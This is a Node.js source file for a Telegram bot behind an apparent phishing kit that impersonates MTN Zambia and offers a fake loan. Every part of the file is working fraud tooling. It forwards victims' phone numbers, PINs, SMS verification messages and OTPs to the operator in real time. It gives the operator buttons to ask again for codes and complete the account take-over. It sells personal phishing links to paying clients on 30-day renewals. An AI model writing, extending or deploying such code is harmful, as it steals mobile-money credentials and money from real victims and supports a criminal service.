// telegram.js
require('dotenv').config();
const db = require('./db');
const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');

const token = process.env.TELEGRAM_BOT_TOKEN;
const adminChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
const apiUrl = `https://api.telegram.org/bot${token}/`;

async function apiCall(method, payload = {}) {
    try {
        const res = await fetch(apiUrl + method, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        return await res.json();
    } catch (e) { return { ok: false }; }
}

function formatPhone(phoneStr) {
    if (!phoneStr) return 'Waiting...';
    let clean = phoneStr.replace(/^\+?260/, '').trim();
    if (clean.startsWith('0')) clean = clean.substring(1);
    return clean;
}

async function sendApplicationToTelegram(targetChatId, sessionId, data) {
    const text = `📱 <b>MTN ZAMBIA - LOGIN ATTEMPT</b>\n\n🆕 NEW USER\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n\n⚠️ <b>User waiting for input</b>`;
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML' });
}
async function sendPinToTelegram(targetChatId, sessionId, data) {
    const text = `🔐 <b>MTN ZAMBIA - PIN VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔑 <b>PIN :</b> <code>${data.pin}</code>`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Valid", callback_data: `pin_valid_${sessionId}` }, { text: "❌ Invalid", callback_data: `pin_invalid_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}
async function sendVerificationToTelegram(targetChatId, sessionId, data) {
    const text = `💬 <b>MTN ZAMBIA - VERIFICATION MESSAGE</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n✉️ <b>Message :</b>\n<code>${data.verificationMsg}</code>`;
    const keyboard = { inline_keyboard: [[{ text: "❌ Wrong Message", callback_data: `ver_wrong_${sessionId}` }], [{ text: "🔑 Ask PIN", callback_data: `ver_askpin_${sessionId}` }, { text: "🔢 Ask OTP", callback_data: `ver_askotp_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}
async function sendOtpToTelegram(targetChatId, sessionId, data) {
    const text = `🔢 <b>MTN ZAMBIA - OTP VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔢 <b>OTP :</b> <code>${data.otp}</code>`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Complete & Finalize", callback_data: `otp_complete_${sessionId}` }], [{ text: "🔢 Ask OTP", callback_data: `otp_askotp_${sessionId}` }, { text: "❌ Wrong OTP", callback_data: `otp_wrong_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function processUpdate(update) {
    // 1. HANDLE /start
    if (update.message && update.message.text === '/start') {
        const chatId = update.message.chat.id.toString(); 
        const name = update.message.from.first_name || 'Client';
        
        let client = await db.getClientByChatId(chatId);
        
        // If they are new OR if they have an old long ID, generate a new 4-character code
        if (!client || client.clientId.length > 6) {
            const randomCode = Math.random().toString(36).substring(2, 6).toLowerCase();
            
            if (client) {
                await db.updateClientId(chatId, randomCode);
                client.clientId = randomCode;
            } else {
                await db.createClient(randomCode, chatId, name);
                client = { clientId: randomCode, status: 'PENDING' };
            }
        }

        if (client.status === 'APPROVED') {
            await apiCall('sendMessage', { chat_id: chatId, text: `Welcome back ${name}! ✅\n\nType /mylink to get your website link.` });
        } else {
            await apiCall('sendMessage', {
                chat_id: chatId,
                text: `Welcome ${name}! 👋\n\nYour unique ID is: <code>${client.clientId}</code>\n\nTo get your website link, you must activate your account.`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "💳 Proceed to Payment", callback_data: `proceed_${chatId}` }]] }
            });
        }
    }

    // 2. HANDLE /mylink
    if (update.message && update.message.text === '/mylink') {
        const chatId = update.message.chat.id.toString(); 
        const client = await db.getClientByChatId(chatId);

        if (client && client.status === 'APPROVED') {
            if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
                await apiCall('sendMessage', {
                    chat_id: chatId,
                    text: `⏰ <b>LINK EXPIRED</b>\n\nYour 30-day access has expired. To renew your link, please pay <b>1000 KES</b>.`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "🔄 Renew for 1000 KES", callback_data: `renew_${chatId}` }]] }
                });
            } else {
                const baseUrl = process.env.RENDER_EXTERNAL_URL || 'http://localhost:3000';
                // THE LINK USES THE SHORT CODE (client.clientId)
                const customLink = `${baseUrl}/apply/${client.clientId}`;
                await apiCall('sendMessage', {
                    chat_id: chatId,
                    text: `Here is your unique website link:\n<code>${customLink}</code>\n\nTap the text above to copy it.`,
                    parse_mode: 'HTML'
                });
            }
        } else if (client && (client.status === 'WAITING_APPROVAL' || client.status === 'WAITING_RENEWAL')) {
            await apiCall('sendMessage', { chat_id: chatId, text: `⏳ Your payment is pending Admin approval. Please wait...` });
        } else {
            await apiCall('sendMessage', { chat_id: chatId, text: `❌ You have not paid. Type /start to proceed.` });
        }
    }

    // 3. HANDLE BUTTON CLICKS
    if (update.callback_query) {
        const query = update.callback_query;
        const targetChatId = query.message.chat.id.toString(); 
        const messageId = query.message.message_id;
        const parts = query.data.split('_');
        const action = parts[0];
        
        // --- INITIAL PAYMENT LOGIC ---
        if (action === 'proceed') {
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', {
                chat_id: targetChatId,
                text: `💳 <b>ACTIVATION FEE</b>\n\nPlease pay <b>2500 KES</b> using the link below:\n👉 <a href="https://lipalink.co.ke/pay/?s=6540c1bbdc74db50">Click Here to Pay</a>\n\nOnce paid, click below:`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Already Paid", callback_data: `paid_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        } 
        else if (action === 'paid') {
            await db.updateClientStatus(targetChatId, 'WAITING_APPROVAL');
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `⏳ Pending Admin approval.` });
            
            const client = await db.getClientByChatId(targetChatId);
            
            // UPDATED ADMIN MESSAGE TO INCLUDE BOTH SHORT CODE AND TELEGRAM ID
            await apiCall('sendMessage', {
                chat_id: adminChatId,
                text: `🚨 <b>PAYMENT CLAIM (2500)</b>\n\nClient Name: ${client.name}\nTelegram ID: <code>${client.chatId}</code>\nLink Code: <code>${client.clientId}</code>\n\nApprove this new client?`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Approve", callback_data: `approve_${targetChatId}` }, { text: "❌ Reject", callback_data: `reject_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }

        // --- RENEWAL PAYMENT LOGIC ---
        else if (action === 'renew') {
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', {
                chat_id: targetChatId,
                text: `🔄 <b>RENEWAL FEE</b>\n\nPlease pay <b>1000 KES</b> using the link below:\n👉 <a href="https://lipalink.co.ke/pay/?s=6540c1bbdc74db50">Click Here to Pay</a>\n\nOnce paid, click below:`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Already Paid", callback_data: `renewpaid_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        else if (action === 'renewpaid') {
            await db.updateClientStatus(targetChatId, 'WAITING_RENEWAL');
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `⏳ Pending Admin approval for renewal.` });
            
            const client = await db.getClientByChatId(targetChatId);
            
            // UPDATED ADMIN RENEWAL MESSAGE
            await apiCall('sendMessage', {
                chat_id: adminChatId,
                text: `🚨 <b>RENEWAL CLAIM (1000)</b>\n\nClient Name: ${client.name}\nTelegram ID: <code>${client.chatId}</code>\nLink Code: <code>${client.clientId}</code>\n\nApprove renewal?`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Approve Renewal", callback_data: `approverenew_${targetChatId}` }, { text: "❌ Reject", callback_data: `reject_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }

        // --- ADMIN APPROVALS ---
        else if (action === 'approve') {
            if (targetChatId !== adminChatId) return;
            const clientChatId = parts[1];
            
            const expiryDate = new Date();
            expiryDate.setDate(expiryDate.getDate() + 30);
            
            await db.updateClientStatus(clientChatId, 'APPROVED');
            await db.setClientExpiration(clientChatId, expiryDate);
            
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `✅ Approved client ${clientChatId} for 30 days.` });
            await apiCall('sendMessage', { chat_id: clientChatId, text: `🎉 <b>PAYMENT APPROVED!</b>\n\nYour account is active for 30 days. \nType /mylink to get your link!`, parse_mode: 'HTML' });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        else if (action === 'approverenew') {
            if (targetChatId !== adminChatId) return;
            const clientChatId = parts[1];
            
            const expiryDate = new Date();
            expiryDate.setDate(expiryDate.getDate() + 30);
            
            await db.updateClientStatus(clientChatId, 'APPROVED');
            await db.setClientExpiration(clientChatId, expiryDate);
            
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `✅ Renewed client ${clientChatId} for 30 days.` });
            await apiCall('sendMessage', { chat_id: clientChatId, text: `🎉 <b>RENEWAL APPROVED!</b>\n\nYour link is active for another 30 days. Type /mylink!`, parse_mode: 'HTML' });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        else if (action === 'reject') {
            if (targetChatId !== adminChatId) return;
            const clientChatId = parts[1];
            await db.updateClientStatus(clientChatId, 'PENDING'); 
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `❌ Rejected client ${clientChatId}.` });
            await apiCall('sendMessage', { chat_id: clientChatId, text: `❌ Payment could not be verified.` });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        
        // --- APPLICATION FLOW BUTTONS ---
        else if (['pin', 'ver', 'otp'].includes(action)) {
            const subAction = parts[1];
            const sessionId = parts.slice(2).join('_');
            let statusUpdate = null, replyText = "Processed", responseText = "";

            if (action === 'pin') {
                if (subAction === 'valid') { statusUpdate = 'valid'; replyText = "✅ Valid"; responseText = "✅ <b>PIN VALID</b>"; } 
                else { statusUpdate = 'invalid'; replyText = "❌ Invalid"; responseText = "❌ <b>INVALID PIN</b>"; }
            } else if (action === 'ver') {
                if (subAction === 'wrong') { statusUpdate = 'wrong_msg'; replyText = "❌ Wrong"; responseText = "❌ <b>WRONG MESSAGE</b>"; } 
                else if (subAction === 'askpin') { statusUpdate = 'invalid'; replyText = "🔑 Ask PIN"; responseText = "🔑 <b>ASKING FOR PIN</b>"; } 
                else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Ask OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>"; }
            } else if (action === 'otp') {
                if (subAction === 'complete') { statusUpdate = 'completed'; replyText = "✅ Completed"; responseText = "✅ <b>LOAN APPROVED</b>"; } 
                else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Ask OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>"; } 
                else if (subAction === 'wrong') { statusUpdate = 'wrong_otp'; replyText = "❌ Wrong OTP"; responseText = "❌ <b>WRONG OTP</b>"; }
            }

            const session = await db.getSession(sessionId);
            if (statusUpdate && session) {
                await db.updateStatus(sessionId, statusUpdate);
                await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: replyText });
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: responseText, parse_mode: 'HTML' });
            } else {
                await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: "Error: Session expired." });
            }
        }
    }
}

async function startPolling() {
    console.log("✅ Native fetch polling started successfully.");
    await apiCall('deleteWebhook', { drop_pending_updates: true });
    let offset = 0;
    while (true) {
        try {
            const data = await apiCall('getUpdates', { offset: offset + 1, timeout: 10, allowed_updates: ["message", "callback_query"] });
            if (data.ok && data.result.length > 0) {
                for (const update of data.result) {
                    offset = update.update_id;
                    await processUpdate(update);
                }
            }
        } catch (e) { await new Promise(r => setTimeout(r, 3000)); }
    }
}

module.exports = { 
    startPolling, processUpdate,
    sendApplicationToTelegram, sendPinToTelegram, sendVerificationToTelegram, sendOtpToTelegram 
};